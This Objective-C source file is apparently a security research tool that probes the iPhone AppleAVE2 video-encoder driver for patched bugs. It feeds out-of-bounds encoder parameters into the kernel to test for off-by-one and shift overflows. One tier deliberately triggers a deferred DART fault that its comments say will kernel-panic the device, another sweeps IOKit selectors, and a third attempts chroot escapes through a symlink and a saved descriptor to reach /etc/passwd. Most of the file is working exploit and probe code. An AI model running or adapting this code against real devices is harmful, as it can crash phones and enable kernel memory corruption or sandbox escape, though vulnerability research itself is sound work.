/*
 * AVE2Probe.m — AppleAVE2 input validation research engine
 *
 * Retargeted for A16 (iPhone 15) / iOS 26.5.2 from original A19/26.6.2 research.
 * All CVEs tested here were patched in iOS 26.7+.
 */

#import "AVE2Probe.h"
#import <VideoToolbox/VideoToolbox.h>
#import <CoreMedia/CoreMedia.h>
#import <CoreVideo/CoreVideo.h>
#include <IOKit/IOKitLib.h>
#include <mach/mach.h>
#include <unistd.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#include <errno.h>

#pragma mark - ProbeResult

@implementation ProbeResult

+ (instancetype)resultWithName:(NSString *)name param:(NSString *)param
                         value:(int)value status:(int)osStatus {
    ProbeResult *r = [[ProbeResult alloc] init];
    r.testName = name;
    r.paramName = param;
    r.paramValue = value;
    r.osStatus = osStatus;
    r.status = (osStatus == noErr) ? ProbeStatusAccepted : ProbeStatusRejected;
    r.timestamp = [NSDate date];
    return r;
}

- (NSString *)description {
    NSString *statusStr;
    switch (self.status) {
        case ProbeStatusAccepted: statusStr = @"ACCEPTED"; break;
        case ProbeStatusRejected: statusStr = @"REJECTED"; break;
        case ProbeStatusError:    statusStr = @"ERROR"; break;
        default:                  statusStr = @"UNKNOWN"; break;
    }
    return [NSString stringWithFormat:@"[%@] %@=%d → %@ (OSStatus %d) %@",
            self.testName, self.paramName, self.paramValue,
            statusStr, self.osStatus,
            self.detail ?: @""];
}

@end

#pragma mark - Helpers

static void dummyCallback(void *ctx, void *ref, OSStatus status,
                           VTEncodeInfoFlags flags, CMSampleBufferRef buf) {
    // discard — we only care about property acceptance
}

static VTCompressionSessionRef createHEVCSession(int w, int h) {
    VTCompressionSessionRef session = NULL;
    NSDictionary *spec = @{
        (NSString *)kVTVideoEncoderSpecification_EnableHardwareAcceleratedVideoEncoder: @YES,
        (NSString *)kVTVideoEncoderSpecification_RequireHardwareAcceleratedVideoEncoder: @YES,
    };
    OSStatus st = VTCompressionSessionCreate(
        kCFAllocatorDefault, w, h, kCMVideoCodecType_HEVC,
        (__bridge CFDictionaryRef)spec, NULL, kCFAllocatorDefault,
        dummyCallback, NULL, &session);
    if (st != noErr) {
        NSLog(@"[AVE2Probe] HEVC session failed (%d), trying H.264", (int)st);
        st = VTCompressionSessionCreate(
            kCFAllocatorDefault, w, h, kCMVideoCodecType_H264,
            (__bridge CFDictionaryRef)spec, NULL, kCFAllocatorDefault,
            dummyCallback, NULL, &session);
        if (st != noErr) {
            NSLog(@"[AVE2Probe] H.264 session also failed: %d", (int)st);
            return NULL;
        }
    }
    return session;
}

static void destroySession(VTCompressionSessionRef session) {
    if (session) {
        VTCompressionSessionInvalidate(session);
        CFRelease(session);
    }
}

static OSStatus setProperty(VTCompressionSessionRef session,
                             NSString *key, int value) {
    return VTSessionSetProperty(session,
        (__bridge CFStringRef)key, (__bridge CFTypeRef)@(value));
}

static int readBackProperty(VTCompressionSessionRef session, NSString *key) {
    CFTypeRef val = NULL;
    OSStatus st = VTSessionCopyProperty(session,
        (__bridge CFStringRef)key, kCFAllocatorDefault, &val);
    if (st != noErr || !val) return -1;
    int result = [(__bridge NSNumber *)val intValue];
    CFRelease(val);
    return result;
}

// Encode one frame to push parameters into the kernel driver
static OSStatus encodeOneFrame(VTCompressionSessionRef session, int w, int h) {
    CVPixelBufferRef pb = NULL;
    OSStatus st = CVPixelBufferCreate(kCFAllocatorDefault, w, h,
        kCVPixelFormatType_420YpCbCr8BiPlanarFullRange,
        (__bridge CFDictionaryRef)@{
            (NSString *)kCVPixelBufferIOSurfacePropertiesKey: @{}
        }, &pb);
    if (st != noErr || !pb) return st;

    CVPixelBufferLockBaseAddress(pb, 0);
    void *y = CVPixelBufferGetBaseAddressOfPlane(pb, 0);
    if (y) memset(y, 0x80,
        CVPixelBufferGetBytesPerRowOfPlane(pb, 0) *
        CVPixelBufferGetHeightOfPlane(pb, 0));
    void *uv = CVPixelBufferGetBaseAddressOfPlane(pb, 1);
    if (uv) memset(uv, 0x80,
        CVPixelBufferGetBytesPerRowOfPlane(pb, 1) *
        CVPixelBufferGetHeightOfPlane(pb, 1));
    CVPixelBufferUnlockBaseAddress(pb, 0);

    st = VTCompressionSessionEncodeFrame(session, pb,
        CMTimeMake(0, 30), kCMTimeInvalid, NULL, NULL, NULL);
    CVPixelBufferRelease(pb);

    if (st == noErr) {
        VTCompressionSessionCompleteFrames(session, kCMTimeInvalid);
    }
    return st;
}

#pragma mark - Tier 1: Temporal Layer OOB

@implementation AVE2Probe

+ (NSArray<ProbeResult *> *)probeTemporalLayerOOB:(ProbeProgressBlock)progress {
    NSMutableArray *results = [NSMutableArray array];
    VTCompressionSessionRef session = createHEVCSession(320, 240);
    if (!session) {
        ProbeResult *r = [[ProbeResult alloc] init];
        r.testName = @"TemporalOOB";
        r.status = ProbeStatusError;
        r.detail = @"Cannot create HW encoder session";
        if (progress) progress(r);
        return @[r];
    }

    VTSessionSetProperty(session, CFSTR("AllowTemporalCompression"), kCFBooleanTrue);
    VTSessionSetProperty(session, CFSTR("AllowFrameReordering"), kCFBooleanTrue);

    // Test values: 1-7 should be accepted, 8 is off-by-one OOB
    int testValues[] = {1, 4, 7, 8};
    for (int i = 0; i < 4; i++) {
        int val = testValues[i];
        OSStatus st = setProperty(session, @"NumberOfTemporalLayers", val);
        ProbeResult *r = [ProbeResult resultWithName:@"TemporalOOB"
                                               param:@"NumberOfTemporalLayers"
                                               value:val status:(int)st];
        if (val == 8 && st == noErr) {
            r.detail = @"OFF-BY-ONE ACCEPTED — bug present on this firmware";
            int rb = readBackProperty(session, @"NumberOfTemporalLayers");
            if (rb == 8) {
                r.detail = [r.detail stringByAppendingString:@" (readback confirmed 8)"];
            }
        } else if (val == 8 && st != noErr) {
            r.detail = @"Value 8 rejected — may be patched or different validation path on A16";
        }
        [results addObject:r];
        if (progress) progress(r);
    }

    // If 8 was accepted, try encoding to push it into the kernel
    ProbeResult *last = results.lastObject;
    if (last.paramValue == 8 && last.status == ProbeStatusAccepted) {
        VTCompressionSessionPrepareToEncodeFrames(session);
        OSStatus encSt = encodeOneFrame(session, 320, 240);
        ProbeResult *enc = [ProbeResult resultWithName:@"TemporalOOB"
                                                 param:@"EncodeWithOOB"
                                                 value:8 status:(int)encSt];
        enc.detail = (encSt == noErr)
            ? @"Frame encoded with temporal_layers=8 — OOB write reached kernel heap"
            : [NSString stringWithFormat:@"Encode failed (%d) — kernel may catch at encode time", (int)encSt];
        [results addObject:enc];
        if (progress) progress(enc);
    }

    destroySession(session);
    return results;
}

#pragma mark - Tier 1b: log2_max_minus4

+ (NSArray<ProbeResult *> *)probeLog2MaxOverflow:(ProbeProgressBlock)progress {
    NSMutableArray *results = [NSMutableArray array];
    VTCompressionSessionRef session = createHEVCSession(320, 240);
    if (!session) {
        ProbeResult *r = [[ProbeResult alloc] init];
        r.testName = @"Log2Max";
        r.status = ProbeStatusError;
        r.detail = @"Cannot create HW encoder session";
        if (progress) progress(r);
        return @[r];
    }

    // Patched limit: <=12. Values 13+ are OOB.
    // Value 28+ causes 1 << 32 overflow on the size calculation.
    int testValues[] = {0, 4, 8, 12, 13, 16, 20, 24, 28, 60};
    for (int i = 0; i < 10; i++) {
        int val = testValues[i];
        OSStatus st = setProperty(session, @"log2_max_minus4", val);
        ProbeResult *r = [ProbeResult resultWithName:@"Log2Max"
                                               param:@"log2_max_minus4"
                                               value:val status:(int)st];
        if (val > 12 && st == noErr) {
            r.detail = @"OVER PATCHED LIMIT — accepted";
            if (val >= 28) {
                r.detail = @"SHIFT OVERFLOW VALUE ACCEPTED — 1<<(val+4) wraps";
            }
        }
        [results addObject:r];
        if (progress) progress(r);
    }

    destroySession(session);
    return results;
}

#pragma mark - Tier 2: VPS/SPS/PPS Bounds

+ (NSArray<ProbeResult *> *)probeVPSSPSPPSBounds:(ProbeProgressBlock)progress {
    NSMutableArray *results = [NSMutableArray array];
    VTCompressionSessionRef session = createHEVCSession(320, 240);
    if (!session) {
        ProbeResult *r = [[ProbeResult alloc] init];
        r.testName = @"VPS_SPS_PPS";
        r.status = ProbeStatusError;
        r.detail = @"Cannot create HW encoder session";
        if (progress) progress(r);
        return @[r];
    }

    // AlphaLayerID — patched limit: <63
    // Value 255 is the sentinel that triggers deferred DART fault
    {
        int vals[] = {0, 32, 62, 63, 64, 100, 254, 255};
        NSString *key = @"RequiredHEVCVideoParameterSetAlphaLayerID";
        for (int i = 0; i < 8; i++) {
            OSStatus st = setProperty(session, key, vals[i]);
            ProbeResult *r = [ProbeResult resultWithName:@"AlphaLayerID"
                                                   param:@"AlphaLayerID"
                                                   value:vals[i] status:(int)st];
            if (vals[i] >= 63 && st == noErr) {
                r.detail = @"OVER PATCHED LIMIT — accepted";
            }
            if (vals[i] == 255 && st == noErr) {
                r.detail = @"SENTINEL 0xFF ACCEPTED — deferred DART fault trigger present";
            }
            [results addObject:r];
            if (progress) progress(r);
        }
    }

    // RepFormatIndex — patched limit: <2
    {
        int vals[] = {0, 1, 2, 3, 10, 50, 255};
        NSString *key = @"RequiredHEVCSequenceParameterSetRepFormatIndex";
        for (int i = 0; i < 7; i++) {
            OSStatus st = setProperty(session, key, vals[i]);
            ProbeResult *r = [ProbeResult resultWithName:@"RepFormatIndex"
                                                   param:@"RepFormatIndex"
                                                   value:vals[i] status:(int)st];
            if (vals[i] >= 2 && st == noErr) {
                r.detail = @"OVER PATCHED LIMIT — accepted";
            }
            [results addObject:r];
            if (progress) progress(r);
        }
    }

    // NumberOfSlices
    {
        int vals[] = {1, 4, 16, 64, 256, 257, 1000};
        for (int i = 0; i < 7; i++) {
            OSStatus st = setProperty(session, @"NumberOfSlices", vals[i]);
            ProbeResult *r = [ProbeResult resultWithName:@"Slices"
                                                   param:@"NumberOfSlices"
                                                   value:vals[i] status:(int)st];
            if (vals[i] > 256 && st == noErr) {
                r.detail = @"OVER EXPECTED LIMIT — accepted";
            }
            [results addObject:r];
            if (progress) progress(r);
        }
    }

    // ChromaQPIndexOffsetMultiPPS — patched limit: <=5
    {
        int vals[] = {0, 3, 5, 6, 10, 50, 255};
        for (int i = 0; i < 7; i++) {
            OSStatus st = setProperty(session, @"ChromaQPIndexOffsetMultiPPS", vals[i]);
            ProbeResult *r = [ProbeResult resultWithName:@"ChromaQP"
                                                   param:@"ChromaQPOffset"
                                                   value:vals[i] status:(int)st];
            if (vals[i] > 5 && st == noErr) {
                r.detail = @"OVER PATCHED LIMIT — accepted";
            }
            [results addObject:r];
            if (progress) progress(r);
        }
    }

    destroySession(session);
    return results;
}

#pragma mark - Tier 3: AlphaLayerID=255 Panic Trigger

+ (NSArray<ProbeResult *> *)probeAlphaLayerSentinel:(ProbeProgressBlock)progress {
    NSMutableArray *results = [NSMutableArray array];

    // WARNING: This test WILL kernel panic if the bug exists.
    // The deferred DART fault fires 90-160s after encode.

    VTCompressionSessionRef session = createHEVCSession(320, 240);
    if (!session) {
        ProbeResult *r = [[ProbeResult alloc] init];
        r.testName = @"AlphaSentinel";
        r.status = ProbeStatusError;
        r.detail = @"Cannot create HW encoder session";
        if (progress) progress(r);
        return @[r];
    }

    // Set AlphaLayerID=255
    OSStatus st = setProperty(session,
        @"RequiredHEVCVideoParameterSetAlphaLayerID", 255);

    ProbeResult *setProp = [ProbeResult resultWithName:@"AlphaSentinel"
                                                 param:@"AlphaLayerID"
                                                 value:255 status:(int)st];
    if (st != noErr) {
        setProp.detail = @"Property rejected — sentinel not reachable via VTSession on this firmware";
        [results addObject:setProp];
        if (progress) progress(setProp);
        destroySession(session);
        return results;
    }

    setProp.detail = @"0xFF accepted — encoding will trigger firmware rejection path";
    [results addObject:setProp];
    if (progress) progress(setProp);

    // Prepare and encode
    VTSessionSetProperty(session, CFSTR("AllowTemporalCompression"), kCFBooleanTrue);
    VTCompressionSessionPrepareToEncodeFrames(session);

    st = encodeOneFrame(session, 320, 240);
    ProbeResult *enc = [ProbeResult resultWithName:@"AlphaSentinel"
                                             param:@"Encode"
                                             value:255 status:(int)st];

    if (st == noErr) {
        enc.detail = @"Frame submitted — firmware will reject with -17691. "
                     @"Stale DMA descriptor is now armed. "
                     @"DART fault expected in 90-160s during session teardown. "
                     @"DEVICE WILL KERNEL PANIC.";
    } else {
        enc.detail = [NSString stringWithFormat:
            @"Encode rejected (%d) — may be caught at submit on A16", (int)st];
    }
    [results addObject:enc];
    if (progress) progress(enc);

    // Do NOT invalidate session immediately — let it tear down naturally
    // to observe whether the deferred DART fault fires.
    // The panic will come from videocodecd teardown or idle timer.

    // But we do need to release eventually. The 90-160s window is for
    // the DART PTE unmap during session teardown.
    destroySession(session);

    ProbeResult *wait = [[ProbeResult alloc] init];
    wait.testName = @"AlphaSentinel";
    wait.paramName = @"DeferredFault";
    wait.status = ProbeStatusRunning;
    wait.detail = @"Session destroyed. If DART fault is armed, kernel panic "
                  @"expected within 90-160s. Check Settings → Privacy → "
                  @"Analytics → Analytics Data for panic-* logs.";
    wait.timestamp = [NSDate date];
    [results addObject:wait];
    if (progress) progress(wait);

    return results;
}

#pragma mark - Tier 4: IOKit Direct

+ (NSArray<ProbeResult *> *)probeIOKitDirect:(ProbeProgressBlock)progress {
    NSMutableArray *results = [NSMutableArray array];

    // Try to find AppleAVE2 service
    NSArray *serviceNames = @[@"AppleAVE2Driver", @"AppleAVE2",
                               @"AVE", @"H11ANEIn"];
    io_service_t service = IO_OBJECT_NULL;
    NSString *foundName = nil;

    for (NSString *name in serviceNames) {
        service = IOServiceGetMatchingService(
            kIOMainPortDefault,
            IOServiceMatching([name UTF8String]));
        if (service != IO_OBJECT_NULL) {
            foundName = name;
            break;
        }
    }

    ProbeResult *svcResult = [[ProbeResult alloc] init];
    svcResult.testName = @"IOKit";
    svcResult.paramName = @"ServiceLookup";
    svcResult.timestamp = [NSDate date];

    if (service == IO_OBJECT_NULL) {
        svcResult.status = ProbeStatusRejected;
        svcResult.detail = @"No AppleAVE2 IOKit service found";
        [results addObject:svcResult];
        if (progress) progress(svcResult);

        // Enumerate video-related services
        io_iterator_t iter;
        kern_return_t kr = IOServiceGetMatchingServices(
            kIOMainPortDefault, IOServiceMatching("IOService"), &iter);
        if (kr == KERN_SUCCESS) {
            io_service_t svc;
            while ((svc = IOIteratorNext(iter)) != IO_OBJECT_NULL) {
                io_name_t name;
                IORegistryEntryGetName(svc, name);
                if (strstr(name, "AVE") || strstr(name, "Video") ||
                    strstr(name, "Encoder") || strstr(name, "H1")) {
                    ProbeResult *r = [[ProbeResult alloc] init];
                    r.testName = @"IOKit";
                    r.paramName = @"VideoService";
                    r.detail = [NSString stringWithUTF8String:name];
                    r.status = ProbeStatusAccepted;
                    r.timestamp = [NSDate date];
                    [results addObject:r];
                    if (progress) progress(r);
                }
                IOObjectRelease(svc);
            }
            IOObjectRelease(iter);
        }
        return results;
    }

    svcResult.status = ProbeStatusAccepted;
    svcResult.detail = [NSString stringWithFormat:@"Found: %@ (handle 0x%x)",
                        foundName, service];
    [results addObject:svcResult];
    if (progress) progress(svcResult);

    // Try opening a connection
    io_connect_t connect = IO_OBJECT_NULL;
    kern_return_t kr = IOServiceOpen(service, mach_task_self(), 0, &connect);
    IOObjectRelease(service);

    ProbeResult *connResult = [[ProbeResult alloc] init];
    connResult.testName = @"IOKit";
    connResult.paramName = @"UserClientOpen";
    connResult.timestamp = [NSDate date];

    if (kr != KERN_SUCCESS) {
        connResult.status = ProbeStatusRejected;
        connResult.detail = [NSString stringWithFormat:
            @"IOServiceOpen failed: 0x%x (%s) — sandbox blocks direct IOKit",
            kr, mach_error_string(kr)];
        [results addObject:connResult];
        if (progress) progress(connResult);
        return results;
    }

    connResult.status = ProbeStatusAccepted;
    connResult.detail = [NSString stringWithFormat:
        @"UserClient opened (connect 0x%x) — direct IOKit access available", connect];
    [results addObject:connResult];
    if (progress) progress(connResult);

    // Probe selectors 0-15
    for (uint32_t sel = 0; sel < 16; sel++) {
        uint64_t output[1] = {0};
        uint32_t outputCnt = 1;
        kr = IOConnectCallScalarMethod(connect, sel, NULL, 0, output, &outputCnt);

        ProbeResult *r = [[ProbeResult alloc] init];
        r.testName = @"IOKit";
        r.paramName = [NSString stringWithFormat:@"Selector_%u", sel];
        r.paramValue = sel;
        r.osStatus = kr;
        r.timestamp = [NSDate date];

        if (kr == KERN_SUCCESS) {
            r.status = ProbeStatusAccepted;
            r.detail = @"Selector responded OK";
        } else if (kr == (kern_return_t)0xe00002c2) { // kIOReturnBadArgument
            r.status = ProbeStatusAccepted;
            r.detail = @"BadArgument — selector EXISTS, needs correct input struct";
        } else if (kr == (kern_return_t)0xe00002bc) { // kIOReturnUnsupported
            r.status = ProbeStatusRejected;
            r.detail = @"Unsupported — selector does not exist";
        } else {
            r.status = ProbeStatusRejected;
            r.detail = [NSString stringWithFormat:@"Error: 0x%x (%s)",
                        kr, mach_error_string(kr)];
        }
        [results addObject:r];
        if (progress) progress(r);
    }

    IOServiceClose(connect);
    return results;
}

#pragma mark - Tier 5: chroot(2) Entitlement

+ (NSArray<ProbeResult *> *)probeChrootEntitlement:(ProbeProgressBlock)progress {
    NSMutableArray *results = [NSMutableArray array];

    // Report environment
    ProbeResult *env = [[ProbeResult alloc] init];
    env.testName = @"Chroot";
    env.paramName = @"Environment";
    env.detail = [NSString stringWithFormat:@"uid=%d euid=%d pid=%d container=%@",
                  getuid(), geteuid(), getpid(), NSHomeDirectory()];
    env.status = ProbeStatusAccepted;
    env.timestamp = [NSDate date];
    [results addObject:env];
    if (progress) progress(env);

    // Create fake root
    NSString *fakeRoot = [NSHomeDirectory()
        stringByAppendingPathComponent:@"Documents/fakeroot"];
    NSFileManager *fm = [NSFileManager defaultManager];
    NSArray *dirs = @[@"etc", @"tmp", @"var", @"var/mobile", @"private"];
    for (NSString *dir in dirs) {
        [fm createDirectoryAtPath:[fakeRoot stringByAppendingPathComponent:dir]
      withIntermediateDirectories:YES attributes:nil error:nil];
    }

    // Plant marker
    NSString *marker = [fakeRoot stringByAppendingPathComponent:@"etc/.chroot_marker"];
    [@"CVE-2026-43689-TEST" writeToFile:marker atomically:YES
                               encoding:NSUTF8StringEncoding error:nil];

    // Plant symlink escape
    NSString *escape = [fakeRoot stringByAppendingPathComponent:@"escape"];
    unlink([escape UTF8String]);
    symlink("/", [escape UTF8String]);

    // Save fd for escape attempt
    int savedRootFd = open("/", O_RDONLY);

    // chdir into fake root
    if (chdir([fakeRoot UTF8String]) != 0) {
        ProbeResult *r = [[ProbeResult alloc] init];
        r.testName = @"Chroot";
        r.paramName = @"chdir";
        r.status = ProbeStatusError;
        r.detail = [NSString stringWithFormat:@"chdir failed: %s", strerror(errno)];
        r.timestamp = [NSDate date];
        [results addObject:r];
        if (progress) progress(r);
        if (savedRootFd >= 0) close(savedRootFd);
        return results;
    }

    // THE TEST
    int ret = chroot([fakeRoot UTF8String]);
    int chrootErrno = errno;

    ProbeResult *chrootResult = [[ProbeResult alloc] init];
    chrootResult.testName = @"Chroot";
    chrootResult.paramName = @"chroot(2)";
    chrootResult.osStatus = chrootErrno;
    chrootResult.timestamp = [NSDate date];

    if (ret == 0) {
        chrootResult.status = ProbeStatusAccepted;
        chrootResult.detail = @"chroot(2) SUCCEEDED — entitlement check MISSING on this firmware";

        // Verify we're in fake root
        struct stat st;
        BOOL markerOK = (stat("/etc/.chroot_marker", &st) == 0);
        ProbeResult *verify = [[ProbeResult alloc] init];
        verify.testName = @"Chroot";
        verify.paramName = @"FakeRootVerify";
        verify.status = markerOK ? ProbeStatusAccepted : ProbeStatusRejected;
        verify.detail = markerOK ? @"Confirmed: running inside fake root"
                                 : @"Marker not found — chroot may not have taken effect";
        verify.timestamp = [NSDate date];
        [results addObject:chrootResult];
        [results addObject:verify];
        if (progress) { progress(chrootResult); progress(verify); }

        // Test symlink escape
        if (stat("/escape/etc/passwd", &st) == 0) {
            ProbeResult *esc = [[ProbeResult alloc] init];
            esc.testName = @"Chroot";
            esc.paramName = @"SymlinkEscape";
            esc.status = ProbeStatusAccepted;
            esc.detail = @"SYMLINK ESCAPE WORKS — real /etc/passwd reachable post-chroot";
            esc.timestamp = [NSDate date];
            [results addObject:esc];
            if (progress) progress(esc);
        }

        // Test fd-based escape
        if (savedRootFd >= 0 && fchdir(savedRootFd) == 0) {
            for (int i = 0; i < 20; i++) chdir("..");
            char cwd[PATH_MAX];
            if (getcwd(cwd, sizeof(cwd)) && (strcmp(cwd, "/") == 0 || strlen(cwd) < 5)) {
                ProbeResult *fdEsc = [[ProbeResult alloc] init];
                fdEsc.testName = @"Chroot";
                fdEsc.paramName = @"FdEscape";
                fdEsc.status = ProbeStatusAccepted;
                fdEsc.detail = @"FD-BASED ESCAPE WORKS — escaped chroot via saved fd + chdir";
                fdEsc.timestamp = [NSDate date];
                [results addObject:fdEsc];
                if (progress) progress(fdEsc);
            }
        }
    } else {
        chrootResult.status = ProbeStatusRejected;
        switch (chrootErrno) {
            case EPERM:
                chrootResult.detail = @"EPERM — kernel root-uid check blocks (expected for uid 501)";
                break;
            case EACCES:
                chrootResult.detail = @"EACCES — sandbox profile filters chroot(2)";
                break;
            default:
                chrootResult.detail = [NSString stringWithFormat:
                    @"Unexpected errno %d: %s", chrootErrno, strerror(chrootErrno)];
                break;
        }
        [results addObject:chrootResult];
        if (progress) progress(chrootResult);
    }

    if (savedRootFd >= 0) close(savedRootFd);

    // Restore cwd to container
    chdir([NSHomeDirectory() UTF8String]);

    return results;
}

#pragma mark - Full Sweep

+ (NSArray<ProbeResult *> *)runFullSweep:(ProbeProgressBlock)progress {
    NSMutableArray *all = [NSMutableArray array];

    // Header
    ProbeResult *header = [[ProbeResult alloc] init];
    header.testName = @"System";
    header.paramName = @"DeviceInfo";
    header.status = ProbeStatusAccepted;
    header.timestamp = [NSDate date];

    struct utsname sys;
    uname(&sys);
    header.detail = [NSString stringWithFormat:
        @"machine=%s sysname=%s release=%s version=%s",
        sys.machine, sys.sysname, sys.release, sys.version];
    [all addObject:header];
    if (progress) progress(header);

    // Run safe tiers (no panic trigger)
    [all addObjectsFromArray:[self probeTemporalLayerOOB:progress]];
    [all addObjectsFromArray:[self probeLog2MaxOverflow:progress]];
    [all addObjectsFromArray:[self probeVPSSPSPPSBounds:progress]];
    [all addObjectsFromArray:[self probeIOKitDirect:progress]];
    [all addObjectsFromArray:[self probeChrootEntitlement:progress]];

    return all;
}

#pragma mark - JSON Export

+ (NSData *)exportResultsAsJSON:(NSArray<ProbeResult *> *)results {
    NSMutableArray *dicts = [NSMutableArray array];
    for (ProbeResult *r in results) {
        [dicts addObject:@{
            @"test": r.testName ?: @"",
            @"param": r.paramName ?: @"",
            @"value": @(r.paramValue),
            @"osStatus": @(r.osStatus),
            @"status": @(r.status),
            @"detail": r.detail ?: @"",
            @"timestamp": [r.timestamp description] ?: @"",
        }];
    }
    return [NSJSONSerialization dataWithJSONObject:dicts
                                          options:NSJSONWritingPrettyPrinted
                                            error:nil];
}

@end
